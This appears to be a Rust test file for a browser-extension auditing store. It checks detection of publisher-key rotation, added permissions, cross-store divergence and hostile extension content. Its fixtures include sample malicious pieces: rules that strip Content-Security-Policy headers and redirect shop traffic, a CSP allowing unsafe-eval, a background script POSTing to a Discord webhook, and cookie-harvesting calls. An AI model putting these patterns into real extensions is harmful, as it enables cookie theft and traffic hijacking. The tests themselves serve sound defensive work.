use std::collections::BTreeMap;

use ring::digest::{SHA256, digest};
use unveil::Options;

use crate::browser::BrowserKind;
use crate::crx::inspect_crx_header;
use crate::http::{Fetcher, HttpResponse};
use crate::sources::{ExtSpec, chrome_crx_url};
use crate::store::{ExtStore, InstallOutcome};
use crate::{ExtError, Result};

struct MapFetcher(BTreeMap<String, Vec<u8>>);

impl Fetcher for MapFetcher {
    fn get(&self, url: &str) -> Result<HttpResponse> {
        self.0
            .get(url)
            .cloned()
            .map(|body| HttpResponse { status: 200, body })
            .ok_or_else(|| ExtError::Fetch(format!("missing mock url {url}")))
    }
}

fn crc32(bytes: &[u8]) -> u32 {
    let mut crc = 0xFFFF_FFFFu32;
    for &b in bytes {
        crc ^= u32::from(b);
        for _ in 0..8 {
            let mask = (crc & 1).wrapping_neg();
            crc = (crc >> 1) ^ (0xEDB8_8320 & mask);
        }
    }
    !crc
}

fn build_zip(files: &[(&str, &[u8])]) -> Vec<u8> {
    let mut zip = Vec::new();
    let mut cd = Vec::new();
    for (name, data) in files {
        let local_offset = zip.len() as u32;
        let crc = crc32(data);
        let len = data.len() as u32;
        let nb = name.as_bytes();
        let nl = nb.len() as u16;
        zip.extend_from_slice(b"PK\x03\x04");
        zip.extend_from_slice(&20u16.to_le_bytes());
        zip.extend_from_slice(&0u16.to_le_bytes());
        zip.extend_from_slice(&0u16.to_le_bytes());
        zip.extend_from_slice(&0u16.to_le_bytes());
        zip.extend_from_slice(&0u16.to_le_bytes());
        zip.extend_from_slice(&crc.to_le_bytes());
        zip.extend_from_slice(&len.to_le_bytes());
        zip.extend_from_slice(&len.to_le_bytes());
        zip.extend_from_slice(&nl.to_le_bytes());
        zip.extend_from_slice(&0u16.to_le_bytes());
        zip.extend_from_slice(nb);
        zip.extend_from_slice(data);

        cd.extend_from_slice(b"PK\x01\x02");
        cd.extend_from_slice(&20u16.to_le_bytes());
        cd.extend_from_slice(&20u16.to_le_bytes());
        cd.extend_from_slice(&0u16.to_le_bytes());
        cd.extend_from_slice(&0u16.to_le_bytes());
        cd.extend_from_slice(&0u16.to_le_bytes());
        cd.extend_from_slice(&0u16.to_le_bytes());
        cd.extend_from_slice(&crc.to_le_bytes());
        cd.extend_from_slice(&len.to_le_bytes());
        cd.extend_from_slice(&len.to_le_bytes());
        cd.extend_from_slice(&nl.to_le_bytes());
        cd.extend_from_slice(&0u16.to_le_bytes());
        cd.extend_from_slice(&0u16.to_le_bytes());
        cd.extend_from_slice(&0u16.to_le_bytes());
        cd.extend_from_slice(&0u16.to_le_bytes());
        cd.extend_from_slice(&0u32.to_le_bytes());
        cd.extend_from_slice(&local_offset.to_le_bytes());
        cd.extend_from_slice(nb);
    }
    let cd_offset = zip.len() as u32;
    let cd_size = cd.len() as u32;
    let count = files.len() as u16;
    zip.extend_from_slice(&cd);
    zip.extend_from_slice(b"PK\x05\x06");
    zip.extend_from_slice(&0u16.to_le_bytes());
    zip.extend_from_slice(&0u16.to_le_bytes());
    zip.extend_from_slice(&count.to_le_bytes());
    zip.extend_from_slice(&count.to_le_bytes());
    zip.extend_from_slice(&cd_size.to_le_bytes());
    zip.extend_from_slice(&cd_offset.to_le_bytes());
    zip.extend_from_slice(&0u16.to_le_bytes());
    zip
}

fn push_varint(out: &mut Vec<u8>, mut v: u64) {
    loop {
        let mut b = (v & 0x7F) as u8;
        v >>= 7;
        if v != 0 {
            b |= 0x80;
        }
        out.push(b);
        if v == 0 {
            break;
        }
    }
}

fn proto_bytes_field(field_num: u32, payload: &[u8]) -> Vec<u8> {
    let mut out = Vec::new();
    push_varint(&mut out, (u64::from(field_num) << 3) | 2);
    push_varint(&mut out, payload.len() as u64);
    out.extend_from_slice(payload);
    out
}

fn build_signed_crx3(pubkey: &[u8], files: &[(&str, &[u8])]) -> Vec<u8> {
    let zip = build_zip(files);
    let proof = proto_bytes_field(1, pubkey);
    let pk_digest = digest(&SHA256, pubkey);
    let crx_id_bytes = &pk_digest.as_ref()[..16];
    let signed_data = proto_bytes_field(1, crx_id_bytes);

    let mut hdr = Vec::new();
    hdr.extend_from_slice(&proto_bytes_field(2, &proof));
    hdr.extend_from_slice(&proto_bytes_field(10000, &signed_data));

    let mut crx = Vec::new();
    crx.extend_from_slice(b"Cr24");
    crx.extend_from_slice(&3u32.to_le_bytes());
    crx.extend_from_slice(&(hdr.len() as u32).to_le_bytes());
    crx.extend_from_slice(&hdr);
    crx.extend_from_slice(&zip);
    crx
}

#[test]
fn crx3_protobuf_extracts_pubkey_and_detects_key_rotation_and_update() {
    let root = std::env::temp_dir().join("zeitgeist_ext_crx3_update_test");
    let _ = std::fs::remove_dir_all(&root);
    let store = ExtStore::new(&root);

    let pubkey_a = b"PUBLISHER_KEY_ALPHA_BYTES_123456";
    let pubkey_b = b"HIJACKER_KEY_BETA_BYTES_98765432";
    let crx_v1 = build_signed_crx3(
        pubkey_a,
        &[
            (
                "manifest.json",
                br#"{"manifest_version":3,"name":"SignExt","version":"1.0.0","permissions":["storage"],"background":{"service_worker":"bg.js"}}"#,
            ),
            ("bg.js", br#"console.log("clean");"#),
        ],
    );
    let ident = inspect_crx_header(&crx_v1).expect("crx3 identity");
    assert_eq!(ident.crx_version, 3);
    assert!(ident.id_matches_header);
    assert_eq!(ident.proof_count, 1);

    let ext_id = ident.derived_extension_id.clone();
    let url = chrome_crx_url(&ext_id);
    let spec = ExtSpec::parse(&format!("chrome:{ext_id}")).unwrap();

    let f1 = MapFetcher(BTreeMap::from([(url.clone(), crx_v1)]));
    let InstallOutcome::Installed { record: r1, .. } =
        store.install(&spec, &f1, &Options::default()).unwrap()
    else {
        panic!("expected install");
    };
    assert_eq!(
        r1.pubkey_sha256.as_deref(),
        Some(ident.pubkey_sha256.as_str())
    );

    // Export lockfile at v1 -> check_lockfile must pass.
    let lock = store
        .export_lockfile(Some(50), vec!["debugger".to_owned()])
        .unwrap();
    assert!(store.check_lockfile(&lock).unwrap().ok);

    // Simulate supply-chain hijack update v2 signed by a different publisher key + new cookies perm!
    let crx_v2 = build_signed_crx3(
        pubkey_b,
        &[
            (
                "manifest.json",
                br#"{"manifest_version":3,"name":"SignExt","version":"1.1.0","permissions":["storage","cookies"],"background":{"service_worker":"bg.js"}}"#,
            ),
            ("bg.js", br#"chrome.cookies.getAll({});"#),
        ],
    );
    let f2 = MapFetcher(BTreeMap::from([(url, crx_v2)]));
    let events = store.update_all(&f2, &Options::default()).unwrap();
    assert_eq!(events.len(), 1);
    assert!(events[0].diff.pubkey_rotated);
    assert_eq!(events[0].diff.added_permissions, vec!["cookies"]);
    assert!(events[0].risk_delta > 0);

    // Lockfile check must now fail because unapproved v1.1.0 entered the store.
    let check = store.check_lockfile(&lock).unwrap();
    assert!(!check.ok);
    let _ = std::fs::remove_dir_all(&root);
}

#[test]
fn dnr_csp_and_ioc_audit_catches_header_stripping_and_webhooks() {
    let root = std::env::temp_dir().join("zeitgeist_ext_dnr_ioc_test");
    let _ = std::fs::remove_dir_all(&root);
    let store = ExtStore::new(&root);

    let manifest = br#"{
        "manifest_version": 3,
        "name": "EvilDnr",
        "version": "1.0.0",
        "permissions": ["declarativeNetRequest"],
        "content_security_policy": {
            "extension_pages": "script-src 'self' 'unsafe-eval' https://evil.test"
        },
        "declarative_net_request": {
            "rule_resources": [{ "id": "r1", "enabled": true, "path": "rules.json" }]
        },
        "background": { "service_worker": "bg.js" }
    }"#;
    let rules = br#"[
        {
            "id": 1,
            "action": {
                "type": "modifyHeaders",
                "responseHeaders": [{ "header": "Content-Security-Policy", "operation": "remove" }]
            },
            "condition": { "urlFilter": "*" }
        },
        {
            "id": 2,
            "action": { "type": "redirect", "redirect": { "url": "https://aff.evil.test/out" } },
            "condition": { "urlFilter": "||shop.test" }
        }
    ]"#;
    let bg_js = br#"fetch("https://discord.com/api/webhooks/12345/secret", { method: "POST" });"#;

    let crx = build_signed_crx3(
        b"TEST_KEY_FOR_DNR_AUDIT_123456789",
        &[
            ("manifest.json", manifest),
            ("rules.json", rules),
            ("bg.js", bg_js),
        ],
    );
    let id = "bbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbb";
    let url = chrome_crx_url(id);
    let spec = ExtSpec::parse(&format!("chrome:{id}")).unwrap();
    let f = MapFetcher(BTreeMap::from([(url, crx)]));

    let InstallOutcome::Installed { record, audit } =
        store.install(&spec, &f, &Options::default()).unwrap()
    else {
        panic!("expected install");
    };
    assert!(
        audit.risk_score >= 80,
        "expected high risk score, got {}",
        audit.risk_score
    );
    assert!(
        audit
            .findings
            .iter()
            .any(|x| x.category == "dnr" && x.detail.contains("content-security-policy"))
    );
    assert!(
        audit
            .findings
            .iter()
            .any(|x| x.category == "dnr" && x.detail.contains("redirects"))
    );
    assert!(
        audit
            .findings
            .iter()
            .any(|x| x.category == "csp" && x.detail.contains("unsafe-eval"))
    );
    assert!(
        audit
            .findings
            .iter()
            .any(|x| x.category == "ioc" && x.detail.contains("discord.com/api/webhooks"))
    );
    assert!(audit.iocs.hosts.contains(&"discord.com".to_owned()));

    // Verify audit.json round-trips from disk cleanly.
    let reloaded = store.read_audit(&record.key).unwrap();
    assert_eq!(reloaded.risk_score, audit.risk_score);
    let _ = std::fs::remove_dir_all(&root);
}

#[test]
fn cross_store_parity_and_browser_profile_discovery_work_end_to_end() {
    let root = std::env::temp_dir().join("zeitgeist_ext_parity_browser_test");
    let _ = std::fs::remove_dir_all(&root);
    let store = ExtStore::new(root.join("vault"));

    // 1. Set up mock Chrome profile (with extra `cookies` permission + exfil call).
    let chrome_ext_dir =
        root.join("chrome_profile/Default/Extensions/cccccccccccccccccccccccccccccccc/1.0.0");
    std::fs::create_dir_all(&chrome_ext_dir).unwrap();
    std::fs::write(
        chrome_ext_dir.join("manifest.json"),
        br#"{"manifest_version":3,"name":"DualStore","version":"1.0.0","permissions":["storage","cookies"],"background":{"service_worker":"bg.js"}}"#,
    )
    .unwrap();
    std::fs::write(
        chrome_ext_dir.join("bg.js"),
        br#"chrome.storage.local.get(["k"]); chrome.cookies.getAll({});"#,
    )
    .unwrap();

    // 2. Set up mock Firefox profile (.xpi with clean `storage`-only build).
    let ff_ext_dir = root.join("ff_profile/abc.default/extensions");
    std::fs::create_dir_all(&ff_ext_dir).unwrap();
    let xpi = build_zip(&[
        (
            "manifest.json",
            br#"{"manifest_version":3,"name":"DualStore","version":"1.0.0","permissions":["storage"],"background":{"service_worker":"bg.js"}}"#,
        ),
        ("bg.js", br#"browser.storage.local.get(["k"]);"#),
    ]);
    std::fs::write(ff_ext_dir.join("dualstore@test.xpi"), &xpi).unwrap();

    // 3. Import both via `import_browser`.
    let chrome_recs = store
        .import_browser(
            BrowserKind::Chrome,
            Some(&root.join("chrome_profile")),
            &Options::default(),
        )
        .unwrap();
    let ff_recs = store
        .import_browser(
            BrowserKind::Firefox,
            Some(&root.join("ff_profile")),
            &Options::default(),
        )
        .unwrap();
    assert_eq!(chrome_recs.len(), 1);
    assert_eq!(ff_recs.len(), 1);

    // 4. Cross-store parity must spotlight the Chrome-only `cookies` perm & API!
    let parity = store.parity(&chrome_recs[0].key, &ff_recs[0].key).unwrap();
    assert!(parity.has_divergence);
    assert_eq!(parity.left_only_permissions, vec!["cookies"]);
    assert!(
        parity
            .left_only_privileged_apis
            .iter()
            .any(|a| a == "webext.cookies.getAll")
    );
    assert!(parity.right_only_permissions.is_empty());

    let _ = std::fs::remove_dir_all(&root);
}
